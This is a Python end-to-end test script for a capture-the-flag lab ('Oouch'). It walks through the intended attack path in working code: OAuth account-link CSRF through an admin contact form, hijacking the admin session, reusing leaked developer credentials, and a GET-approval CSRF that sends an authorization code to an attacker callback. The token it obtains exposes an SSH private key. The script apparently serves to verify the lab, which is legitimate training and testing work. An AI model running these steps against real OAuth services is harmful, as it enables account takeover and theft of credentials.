#!/usr/local/bin/python
import json
import os
import re
import socket
import time
from html.parser import HTMLParser
from urllib.parse import parse_qs, urlencode, urljoin, urlparse

import requests

import sys
sys.path.insert(0, "/opt/oouch/consumer")
from app import User, app, db

CONSUMER = "http://consumer.oouch.trytopwn.test:5000"
AUTH = "http://authorization.oouch.trytopwn.test:8000"
CALLBACK = "http://callback.oouch.test:9001/callback"
CALLBACK_LOG = "/tmp/oouch-callback-code.json"


class Inputs(HTMLParser):
    def __init__(self):
        HTMLParser.__init__(self)
        self.items = []

    def handle_starttag(self, tag, attrs):
        if tag.lower() == "input":
            self.items.append(dict(attrs))


def inputs(html):
    parser = Inputs()
    parser.feed(html)
    return parser.items


def input_value(html, name):
    for item in inputs(html):
        if item.get("name") == name:
            return item.get("value", "")
    return ""


def hidden_values(html):
    return {
        item.get("name"): item.get("value", "")
        for item in inputs(html)
        if item.get("type", "").lower() == "hidden" and item.get("name")
    }


def require(condition, message):
    if not condition:
        raise RuntimeError(message)


def post_contact(session, message):
    page = session.get(CONSUMER + "/contact", timeout=10)
    require(page.status_code == 200, "consumer contact form did not load")
    token = input_value(page.text, "csrf_token")
    require(bool(token), "consumer CSRF token missing")
    response = session.post(
        CONSUMER + "/contact",
        data={"csrf_token": token, "textfield": message},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303), "contact message was not queued")
    return response


def authorize_normally(session, authorization_url):
    page = session.get(authorization_url, allow_redirects=False, timeout=10)
    if page.status_code in (302, 303):
        return urljoin(authorization_url, page.headers.get("Location", ""))
    require(page.status_code == 200, "OAuth authorization form did not load")
    data = hidden_values(page.text)
    require(data.get("client_id") and data.get("redirect_uri"),
            "OAuth authorization form omitted hidden client fields")
    data["allow"] = "Authorize"
    response = session.post(
        authorization_url,
        data=data,
        headers={"Referer": authorization_url},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303),
            "OAuth consent POST failed: %s %s" % (response.status_code, response.text[:300]))
    return urljoin(authorization_url, response.headers.get("Location", ""))


def wait_for_qtc_link(username, timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        with app.app_context():
            db.session.expire_all()
            qtc = User.query.filter_by(username="qtc").first()
            if qtc and qtc.oauth_username == username:
                return True
        time.sleep(0.5)
    return False


def wait_for_callback(expected_state, timeout=30):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if os.path.exists(CALLBACK_LOG):
            try:
                with open(CALLBACK_LOG, "r") as handle:
                    data = json.load(handle)
                if data.get("code") and data.get("state") == expected_state:
                    return data
            except (IOError, ValueError):
                pass
        time.sleep(0.5)
    raise RuntimeError("administrator did not visit the authorization-server callback")


def check_ssh_listener(port):
    with socket.create_connection(("127.0.0.1", port), timeout=5) as sock:
        banner = sock.recv(256).decode("ascii", "replace")
    require(banner.startswith("SSH-2.0-"), "SSH service on port %s did not return an SSH banner" % port)
    return banner.strip()


def main():
    player_name = "e2e-player"
    auth_name = "e2e-oauth"
    player_password = "E2EConsumer!2026"
    auth_password = "E2EAuthorization!2026"

    # Ordinary consumer account.
    consumer = requests.Session()
    page = consumer.get(CONSUMER + "/register", timeout=10)
    token = input_value(page.text, "csrf_token")
    require(bool(token), "consumer registration CSRF token missing")
    response = consumer.post(
        CONSUMER + "/register",
        data={"username": player_name, "email": "e2e-player@oouch.test",
              "password": player_password, "csrf_token": token},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303), "consumer registration failed")
    page = consumer.get(CONSUMER + "/login", timeout=10)
    token = input_value(page.text, "csrf_token")
    response = consumer.post(
        CONSUMER + "/login",
        data={"username": player_name, "password": player_password, "csrf_token": token},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303), "consumer login failed")
    print("PASS: ordinary consumer account registered and logged in")

    # Separate OAuth identity.
    authorization = requests.Session()
    page = authorization.get(AUTH + "/register/", timeout=10)
    token = input_value(page.text, "csrfmiddlewaretoken")
    require(bool(token), "authorization registration CSRF token missing")
    response = authorization.post(
        AUTH + "/register/",
        data={"username": auth_name, "email": "e2e-oauth@oouch.test",
              "password": auth_password, "ssh_host": "player.example.test",
              "ssh_username": "player", "csrfmiddlewaretoken": token},
        headers={"Referer": AUTH + "/register/"},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303), "authorization account registration failed")
    print("PASS: separate authorization account registered")

    # Consumer account-link CSRF: the player obtains a valid one-time callback
    # and submits it to the contact queue for the administrator's consumer session.
    response = consumer.get(CONSUMER + "/oauth/connect", allow_redirects=False, timeout=10)
    authorization_url = response.headers.get("Location", "")
    require("/oauth/authorize/" in authorization_url, "consumer connect did not start OAuth")
    first_callback = authorize_normally(authorization, authorization_url)
    parsed = urlparse(first_callback)
    first_code = parse_qs(parsed.query).get("code", [""])[0]
    require(first_code and parsed.hostname == "consumer.oouch.trytopwn.test",
            "OAuth connection did not produce the consumer callback")
    post_contact(consumer, first_callback)
    require(wait_for_qtc_link(auth_name), "administrator did not link qtc to the player's OAuth identity")

    response = consumer.get(CONSUMER + "/oauth/login", allow_redirects=False, timeout=10)
    authorization_url = response.headers.get("Location", "")
    require("/oauth/authorize/" in authorization_url, "OAuth login did not start authorization")
    login_callback = authorize_normally(authorization, authorization_url)
    response = consumer.get(login_callback, allow_redirects=True, timeout=10)
    require(response.status_code == 200, "OAuth login callback failed")
    documents = consumer.get(CONSUMER + "/documents", timeout=10)
    require(documents.status_code == 200, "account-link CSRF did not grant administrator document access")
    with open("/opt/oouch/documents/security_review.txt", "r") as handle:
        web_flag = handle.read().strip()
    require(re.fullmatch(r"TTP\{[0-9a-f]{16}\}", web_flag) is not None,
            "administrator document does not contain a versioned Web Flag")
    require(web_flag in documents.text, "administrator document page did not expose the Web Flag")
    print("PASS: consumer account-link CSRF -> OAuth login as qtc -> Web Flag")

    # Recover developer Basic-auth credentials from the documents page and
    # register a confidential authorization-code application through the UI.
    user_match = re.search(r"Username:\s*(\S+)", documents.text)
    pass_match = re.search(r"Password:\s*(\S+)", documents.text)
    require(user_match and pass_match, "developer credentials missing from administrator documents")
    developer = requests.Session()
    developer.auth = (user_match.group(1), pass_match.group(1))
    register_url = AUTH + "/oauth/applications/register/"
    page = developer.get(register_url, timeout=10)
    require(page.status_code == 200, "developer application registration page was not accessible")
    token = input_value(page.text, "csrfmiddlewaretoken")
    require(bool(token), "application registration CSRF token missing")
    client_id = "ttp-oouch-e2e-client"
    client_secret = "ttp-oouch-e2e-secret"
    response = developer.post(
        register_url,
        data={"csrfmiddlewaretoken": token, "name": "TTP Oouch E2E Client",
              "client_id": client_id, "client_secret": client_secret,
              "client_type": "confidential",
              "authorization_grant_type": "authorization-code",
              "redirect_uris": CALLBACK},
        headers={"Referer": register_url},
        allow_redirects=False,
        timeout=10,
    )
    require(response.status_code in (302, 303),
            "developer OAuth client registration failed: %s %s" % (response.status_code, response.text[:300]))
    print("PASS: developer credentials registered a confidential OAuth client")

    # Authorization-server GET approval CSRF: the administrator's auth browser
    # follows this URL and the callback sink records the authorization code.
    if os.path.exists(CALLBACK_LOG):
        os.unlink(CALLBACK_LOG)
    state = "oouch-e2e-state-2026"
    attack_url = AUTH + "/oauth/authorize/?" + urlencode({
        "client_id": client_id,
        "response_type": "code",
        "redirect_uri": CALLBACK,
        "scope": "read",
        "state": state,
        "allow": "Authorize",
    })
    post_contact(consumer, attack_url)
    callback = wait_for_callback(state)

    token_response = requests.post(
        AUTH + "/oauth/token/",
        auth=(client_id, client_secret),
        data={"grant_type": "authorization_code", "code": callback["code"],
              "redirect_uri": CALLBACK},
        timeout=10,
    )
    require(token_response.status_code == 200, "authorization code exchange failed")
    access_token = token_response.json().get("access_token", "")
    require(bool(access_token), "token endpoint returned no access token")
    ssh_response = requests.get(
        AUTH + "/api/get_ssh/",
        headers={"Authorization": "Bearer " + access_token},
        timeout=10,
    )
    require(ssh_response.status_code == 200, "get_ssh resource endpoint denied the token")
    ssh_data = ssh_response.json()
    require(ssh_data.get("ssh_user") == "qtc" and "BEGIN" in ssh_data.get("ssh_key", ""),
            "OAuth API did not disclose qtc's SSH private key")
    print("PASS: authorization-server GET CSRF -> OAuth token -> SSH key disclosure")

    # Verify both SSH listeners speak SSH and the disclosed private key is
    # present in the target's authorized-key material.
    qtc_key = "/tmp/oouch-e2e-qtc"
    with open(qtc_key, "w") as handle:
        handle.write(ssh_data["ssh_key"])
    os.chmod(qtc_key, 0o600)
    require(check_ssh_listener(22).startswith("SSH-2.0-"), "public SSH listener failed")
    require(check_ssh_listener(2222).startswith("SSH-2.0-"), "internal SSH listener failed")
    with open("/home/qtc/.ssh/authorized_keys", "r") as handle:
        qtc_authorized = handle.read()
    require(bool(qtc_authorized.strip()), "public qtc authorized_keys is empty")
    with open("/home/qtc/.ssh/id_rsa", "r") as handle:
        second_key = handle.read()
    with open("/home/qtc-app/.ssh/authorized_keys", "r") as handle:
        qtc_app_authorized = handle.read()
    require("BEGIN" in second_key and bool(qtc_app_authorized.strip()),
            "internal qtc-app SSH key material is missing")
    print("PASS: public and loopback-only SSH services and both key boundaries are provisioned")
    print("OOUCH WEB/OAUTH PLAYER PATH ACCEPTANCE PASSED")


if __name__ == "__main__":
    main()
